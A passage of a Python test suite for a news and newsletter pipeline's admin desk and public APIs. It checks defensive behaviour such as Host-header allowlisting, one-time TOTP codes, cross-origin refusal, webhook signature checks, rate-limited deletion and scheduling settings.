    c = http.client.HTTPConnection("127.0.0.1", web.port, timeout=10)
    c.request("POST", "/admin/login", "password=correct+horse", {"Host": f"rebind.example:{web.port}", "Origin": f"http://rebind.example:{web.port}", "Content-Type": "application/x-www-form-urlencoded"})
    assert c.getresponse().status == 421
    c.close()


def test_desk_host_names_from_settings():
    from pipeline import security as sec
    hosts = sec.desk_hosts(8100, "bought-vps.tail1234.ts.net, desk.internal:443")
    assert {"localhost:8100", "127.0.0.1:8100", "bought-vps.tail1234.ts.net", "bought-vps.tail1234.ts.net:8100", "desk.internal:443"} <= hosts
    assert "desk.internal" not in hosts and "evil.test:8100" not in hosts


def test_desk_sign_in_needs_password_and_a_fresh_code(web):
    from pipeline import security as sec
    secret = sec.new_totp_secret()
    web.app.codes = sec.CodeCheck(secret)
    assert 'name="code"' in web.call("GET", "/admin/login").text
    now_code = sec.totp(secret, int(time.time() // 30))
    assert web.call("POST", "/admin/login", "password=correct+horse").status == 401                     # no code
    assert web.call("POST", "/admin/login", "password=correct+horse&code=000000" if now_code != "000000" else "password=correct+horse&code=111111").status == 401
    assert web.call("POST", "/admin/login", f"password=wrong&code={now_code}").status == 401             # right code, wrong password; must not consume the code
    r = web.call("POST", "/admin/login", f"password=correct+horse&code={now_code}")
    assert r.status == 303 and "bought_admin=" in r.headers["Set-Cookie"]
    assert web.call("POST", "/admin/login", f"password=correct+horse&code={now_code}").status == 401     # the same code can't be used twice


def test_sign_in_identifies_the_failing_field_without_consuming_good_code(web):
    from pipeline import security as sec
    secret = sec.new_totp_secret()
    web.app.codes = sec.CodeCheck(secret)
    code = sec.totp(secret, int(time.time() // 30))
    wrong = web.call("POST", "/admin/login", f"password=wrong&code={code}")
    assert wrong.status == 401 and "password is incorrect" in wrong.text
    missing = web.call("POST", "/admin/login", "password=correct+horse&code=abc")
    assert missing.status == 401 and "authenticator code is incorrect" in missing.text
    good = web.call("POST", "/admin/login", f"password=correct+horse&code={code}")
    assert good.status == 303
    replay = web.call("POST", "/admin/login", f"password=correct+horse&code={code}")
    assert replay.status == 401 and "already used" in replay.text


def test_desk_sign_in_from_another_site_is_refused(web):
    r = web.call("POST", "/admin/login", "password=correct+horse", origin=False)
    assert r.status == 403


def test_codes_match_the_published_test_vectors():
    from pipeline import security as sec
    secret = "GEZDGNBVGY3TQOJQGEZDGNBVGY3TQOJQ"            # RFC 6238 appendix B, SHA-1
    for t, expected in ((59, "287082"), (1111111109, "081804"), (1234567890, "005924"), (2000000000, "279037")):
        assert sec.totp(secret, t // 30) == expected
    check = sec.CodeCheck(secret)
    assert check.verify("287 082", now=59) and not check.verify("287082", now=59)
    assert not sec.CodeCheck(secret).verify("287082", now=59 + 120)      # four minutes late


def test_mail_events_from_ses(web, monkeypatch):
    monkeypatch.setenv("BOUGHT_MAIL_WEBHOOK_SECRET", "resend-signing-secret")
    monkeypatch.setenv("BOUGHT_SES_WEBHOOK_SECRET", "s3cret")
    monkeypatch.setenv("BOUGHT_SES_TOPIC_ARN", "arn:aws:sns:eu-west-1:1:bought")
    desk = web.env.desk
    mailer.subscribe(desk, "a@x.test", web.app.clock())
    token = desk.execute("SELECT token FROM subscribers").fetchone()[0]
    mailer.confirm(desk, token, web.app.clock())
    note = {"Type": "Notification", "TopicArn": "arn:aws:sns:eu-west-1:1:bought", "Message": json.dumps({"notificationType": "Bounce", "bounce": {"bounceType": "Permanent", "bouncedRecipients": [{"emailAddress": "a@x.test"}]}})}
    body = json.dumps(note)
    assert web.call("POST", "/api/mail-events/wrong", body, ctype="text/plain").status == 401
    assert web.call("POST", "/api/mail-events", body, ctype="text/plain").status == 401               # unsigned
    assert desk.execute("SELECT status FROM subscribers").fetchone()[0] == "confirmed"
    assert web.call("POST", "/api/mail-events/s3cret", body, ctype="text/plain").status == 401        # path secret cannot authenticate SNS
    monkeypatch.setattr(mailer, "verify_sns", lambda payload, topic: topic == "arn:aws:sns:eu-west-1:1:bought")
    assert web.call("POST", "/api/mail-events/s3cret", body, ctype="text/plain").status == 200
    assert desk.execute("SELECT status FROM subscribers").fetchone()[0] == "bounced"


def test_the_readers_page_has_the_file_first_and_a_count_for_every_country(web):
    d = web.env.desk
    for email, country in (("a@x.test", "IN"), ("b@x.test", "IN"), ("c@x.test", "US"), ("d@x.test", "")):
        mailer.subscribe(d, email, NOW, country)
    mailer.block(d, "b@x.test", NOW)
    html = web.call("GET", "/admin/readers?country=IN", cookie=web.login()).text
    assert html.index('id="list-file"') < html.index('class="stats"') < html.index('id="rd-country"')
    assert re.search(r'value="IN" selected data-cc="IN" data-n="2" data-on="1">IN \(2\)<', html)
    assert "Any country (4)" in html and "No country given (1)" in html
    assert "By country" not in html and "c@x.test" not in html
    row = html[html.index("<td>a@x.test</td>"):]
    assert 0 < row.index('data-del="a@x.test"') < row.index(">Block</button>")
    for js in re.findall(r"<script>(.*?)</script>", html, re.S):
        assert server.sec.script_hash(js) in server.DESK_CSP


def test_deleting_an_email_needs_the_delete_password(web):
    d, cookie = web.env.desk, web.login()
    for n in range(4):
        mailer.subscribe(d, f"r{n}@x.test", NOW)
    left = lambda: d.execute("SELECT COUNT(*) FROM subscribers").fetchone()[0]
    def press(n, **form):
        r = web.call("POST", "/admin/readers/delete", urlencode({"email": f"r{n}@x.test", "country": "none", **form}), cookie=cookie)
        assert r.status == 303 and "country=none" in r.headers["Location"]
        return unquote(r.headers["Location"])
    assert web.call("POST", "/admin/readers/delete", "email=r0@x.test&password=Test-delete-1", ).status == 401
    assert 'name="again"' in web.call("GET", "/admin/readers", cookie=cookie).text
    assert "at least 8" in press(0, password="short", again="short") and "not the same" in press(0, password="Test-delete-1", again="Test-delete-2")
    assert left() == 4 and not web.app.has_delete_password()
    assert "is deleted" in press(0, password="Test-delete-1", again="Test-delete-1") and left() == 3
    saved = dk.data_dir() / server.DELETE_PASSWORD
    assert "Test-delete-1" not in saved.read_text() and saved.stat().st_mode & 0o777 == 0o600
    assert 'name="again"' not in web.call("GET", "/admin/readers", cookie=cookie).text
    assert "is wrong" in press(1) and "is wrong" in press(1, password="new-password-9", again="new-password-9") and left() == 3
    assert "is deleted" in press(1, password="Test-delete-1") and left() == 2
    for _ in range(3):
        assert "is wrong" in press(2, password="nope")
    assert "Too many" in press(2, password="Test-delete-1") and left() == 2


def test_public_newsroom_totals_are_read_only_and_fail_without_partial_counts(web):
    root=web.env.tmp/'public/issues';root.mkdir()
    (root/'index.json').write_text(json.dumps({'dates':['2026-11-05']}))
    folder=root/'2026-11-05';folder.mkdir()
    (folder/'issue.json').write_text(json.dumps({'issue':'2026-11-05','stories':[{'uid':'a1','video':'wide.mp4','reel':'tall.mp4'},{'uid':'a2'}],'videos':[]}))
    result=web.call('GET','/api/newsroom/stats');assert result.status==200
    data=json.loads(result.text)
    assert data['pool']['stored_items']==6 and data['published_articles']==2
    assert data['video_reports']==1 and data['editions']==1
    assert 'canonical_url' not in result.text and 'access_token' not in result.text
    (folder/'issue.json').unlink();web.app._newsroom_totals=(0,None)
    result=web.call('GET','/api/newsroom/stats');assert result.status==503
    assert 'published_articles' not in result.text and str(web.env.tmp) not in result.text


def test_explicit_password_only_mode_preserves_password_check(env, monkeypatch):
    monkeypatch.setenv("BOUGHT_ADMIN_TOTP", "GEZDGNBVGY3TQOJQGEZDGNBVGY3TQOJQ")
    monkeypatch.setenv("BOUGHT_ADMIN_AUTH_MODE", "password")
    app = server.App()
    assert app.codes is None
    assert app.password_ok("correct horse")
    assert not app.password_ok("wrong")


def test_discussion_is_shared_but_only_author_can_edit(web):
    issue = web.env.tmp / "public" / "issues" / D
    issue.mkdir(parents=True)
    (issue / "issue.json").write_text(json.dumps({"issue": D, "stories": [{"uid": "article-a"}, {"uid": "article-b"}]}))
    issue_thread = f"/api/discussion?issue={D}&thread=issue"
    article_thread = f"/api/discussion?issue={D}&thread=article-a"
    reader_a, reader_b = "Bearer " + "a" * 64, "Bearer " + "b" * 64

    def post(path, authorization, ip, origin=True, **data):
        return web.call("POST", path, json.dumps(data), ctype="application/json", authorization=authorization,
                        ip=ip, origin=origin)

    def read(path, authorization=None):
        response = web.call("GET", path, authorization=authorization)
        assert response.status == 200 and response.headers["Cache-Control"] == "no-store"
        return json.loads(response.text)

    draft = dict(action="post", requestId="first", name="ReaderA001", body="Shared issue comment")
    assert post(issue_thread, reader_a, "192.0.2.1", origin=False, **draft).status == 403
    made = post(issue_thread, reader_a, "192.0.2.1", **draft)
    assert made.status == 200
    cid = json.loads(made.text)["id"]
    duplicate = post(issue_thread, reader_a, "192.0.2.1", **draft)
    assert json.loads(duplicate.text)["id"] == cid
    public = read(issue_thread, reader_b)
    assert public["counts"] == {"issue": 1}
    remote, = public["comments"]
    assert remote["body"] == draft["body"] and not remote["mine"]
    assert "owner" not in remote
    assert read(issue_thread, reader_a)["comments"][0]["mine"]
    assert post(issue_thread, reader_b, "192.0.2.2", action="edit", id=cid, body="Someone else").status == 403
    assert post(article_thread, reader_b, "192.0.2.2", action="post", requestId="reply", parent=cid,
                name="ReaderB002", body="Wrong thread").status == 404
    assert post(article_thread, reader_b, "192.0.2.2", action="post", requestId="own", name="ReaderB002",
                body="Shared article comment").status == 200
    assert read(article_thread, reader_a)["comments"][0]["body"] == "Shared article comment"
    assert read(issue_thread)["counts"] == {"issue": 1, "article-a": 1}


def test_real_engagement_ignores_published_sample_counts(web):
    folder = web.env.tmp / "public" / "issues" / D
    folder.mkdir(parents=True)
    (folder / "issue.json").write_text(json.dumps({
        "stories": [{"id": 0, "uid": "article-a"}],
        "polls": {"pulse": {"o": ["A", "B"], "v": [300, 800]}},
        "rx": {"0": [400, 500, 600, 700]},
    }))
    url = f"/api/engagement?issue={D}"
    a, b = "Bearer " + "a" * 64, "Bearer " + "b" * 64

    def act(reader, kind, target, choice):
        response = web.call("POST", url, json.dumps(dict(kind=kind, target=target, choice=choice)),
                            ctype="application/json", authorization=reader, origin=True)
        assert response.status == 200
        return json.loads(response.text)

    empty = web.call("GET", url)
    assert empty.headers["Cache-Control"] == "no-store"
    assert json.loads(empty.text)["poll"]["pulse"]["counts"] == [0, 0]
    assert act(a, "poll", "pulse", 0)["poll"]["pulse"] == {"counts": [1, 0], "mine": 0}
    assert act(a, "poll", "pulse", 1)["poll"]["pulse"] == {"counts": [1, 0], "mine": 0}
    assert act(b, "poll", "pulse", 1)["poll"]["pulse"] == {"counts": [1, 1], "mine": 1}
    assert act(a, "reaction", "article-a", 2)["reaction"]["article-a"]["counts"] == [0, 0, 1, 0]
    assert act(a, "reaction", "article-a", 1)["reaction"]["article-a"]["counts"] == [0, 1, 0, 0]
    assert act(a, "reaction", "article-a", None)["reaction"]["article-a"]["counts"] == [0, 0, 0, 0]


def test_reading_progress_requires_explicit_pairing_and_disconnects(web):
    folder = web.env.tmp / "public" / "issues" / D
    folder.mkdir(parents=True)
    (folder / "issue.json").write_text(json.dumps({"stories": [{"uid": "a"}, {"uid": "b"}]}))
    a, b, c = ("Bearer " + letter * 64 for letter in "abc")

    def post(reader, action, **fields):
        return web.call("POST", "/api/reading-progress", json.dumps(dict(issue=D, action=action, **fields)),
                        ctype="application/json", authorization=reader, origin=True)

    def valid(reader, action, **fields):
        response = post(reader, action, **fields)
        assert response.status == 200 and response.headers["Cache-Control"] == "no-store"
        return json.loads(response.text)

    assert post(None, "sync").status == 403
    assert valid(a, "enable", opened={D: [0, 999, "fake"]}) == {"enabled": True, "read": ["a"]}
    assert valid(b, "sync") == {"enabled": False}
    code = valid(a, "code")["code"]
    assert valid(b, "connect", code=code, opened={D: [1]})["read"] == ["a", "b"]
    assert post(c, "connect", code=code).status == 400
    assert valid(a, "sync")["read"] == ["a", "b"]
    assert valid(b, "disconnect") == {"enabled": False}
    assert valid(b, "sync") == {"enabled": False}
    assert valid(a, "sync")["read"] == ["a", "b"]
    assert valid(a, "disconnect") == {"enabled": False}
    assert valid(a, "enable")["read"] == []


def test_the_settings_page_asks_in_utc_and_keeps_the_zone(env):
    now = datetime(2026, 12, 30, 13, 0, tzinfo=timezone.utc)
    dk.save_settings(env.desk, {"publish_time": "08:55", "publish_zone": "NZ-CHAT"})
    dk.save_settings(env.desk, {"publish_utc": "19:10"}, now)                          # what the page shows, saved unchanged
    s = dk.get_settings(env.desk)
    assert (s["publish_time"], s["publish_zone"]) == ("08:55", "NZ-CHAT")
    assert dk.stamp(dk.due_at("2026-12-31", s)) == "2026-12-30T19:10:00Z"
    dk.save_settings(env.desk, {"publish_utc": "06:30", "prepare_hours": "8"}, now)
    s = dk.get_settings(env.desk)
    assert dk.stamp(dk.due_at("2026-12-31", s)) == "2026-12-31T06:30:00Z" and dk.stamp(dk.start_at("2026-12-31", s)) == "2026-12-30T22:30:00Z"
    for bad in ({"publish_utc": "25:00"}, {"publish_utc": "noon"}, {"prepare_hours": "5"}, {"prepare_hours": "19"}, {"prepare_hours": "x"}):
        with pytest.raises(ValueError):
            dk.save_settings(env.desk, bad, now)


def test_saving_the_times_shows_them_back(env, web):
    cookie = web.login()
    r = web.call("POST", "/admin/settings", "publish_utc=19%3A10&prepare_hours=10&mail_morning=09%3A00", cookie=cookie)
    assert r.status == 303 and r.headers["Location"].startswith("/admin/settings?")
    page = web.call("GET", "/admin/settings", cookie=cookie).text
    assert 'name="publish_utc" value="19:10"' in page and '<option value="10" selected>' in page and "09:10 UTC" in page and 'value="09:00"' in page


def test_every_admin_page_starts_with_the_utc_clock():
    from datetime import datetime, timezone
    from pipeline import admin_pages, server
    bar = admin_pages.clock_bar(datetime(2027, 1, 1, 5, 4, 9, tzinfo=timezone.utc))
    assert "UTC time" in bar and ">Fri 1 Jan 2027 · 05:04:09</b>" in bar and 'data-at="1798779849000"' in bar
    page = admin_pages.shell("Home", "dash", "x")
    assert page.index('<div class="utc">') < page.index('<nav aria-label="Main">') and f"<script>{admin_pages.CLOCK_JS}</script>" in page
    assert server.sec.script_hash(admin_pages.CLOCK_JS) in server.DESK_CSP        # or the clock would stand still
    assert admin_pages.utc("2026-11-11T06:30:00Z") == "11 Nov 06:30 UTC" and "India" not in admin_pages.clock(datetime(2027, 1, 1, 7, 10, tzinfo=timezone.utc))


def test_lists_change_in_place_and_emails_has_no_separate_block_box(env, web):
    from pipeline import admin_pages, server
    assert server.sec.script_hash(admin_pages.SWAP_JS) in server.DESK_CSP
    cookie = web.login()
    for path in ("/admin/news", "/admin/readers"):
        page = web.call("GET", path, cookie=cookie).text
        assert page.count("<div data-part>") == 1 and f"<script>{admin_pages.SWAP_JS}</script>" in page, path
        part = page[page.index("<div data-part>"):]
        assert 'method="get"' in part or "<form" in part, path          # the filter sits inside the part that is swapped
    readers = web.call("GET", "/admin/readers", cookie=cookie).text
    assert "Block an address" not in readers and 'name="status"' in readers[readers.index("<div data-part>"):]
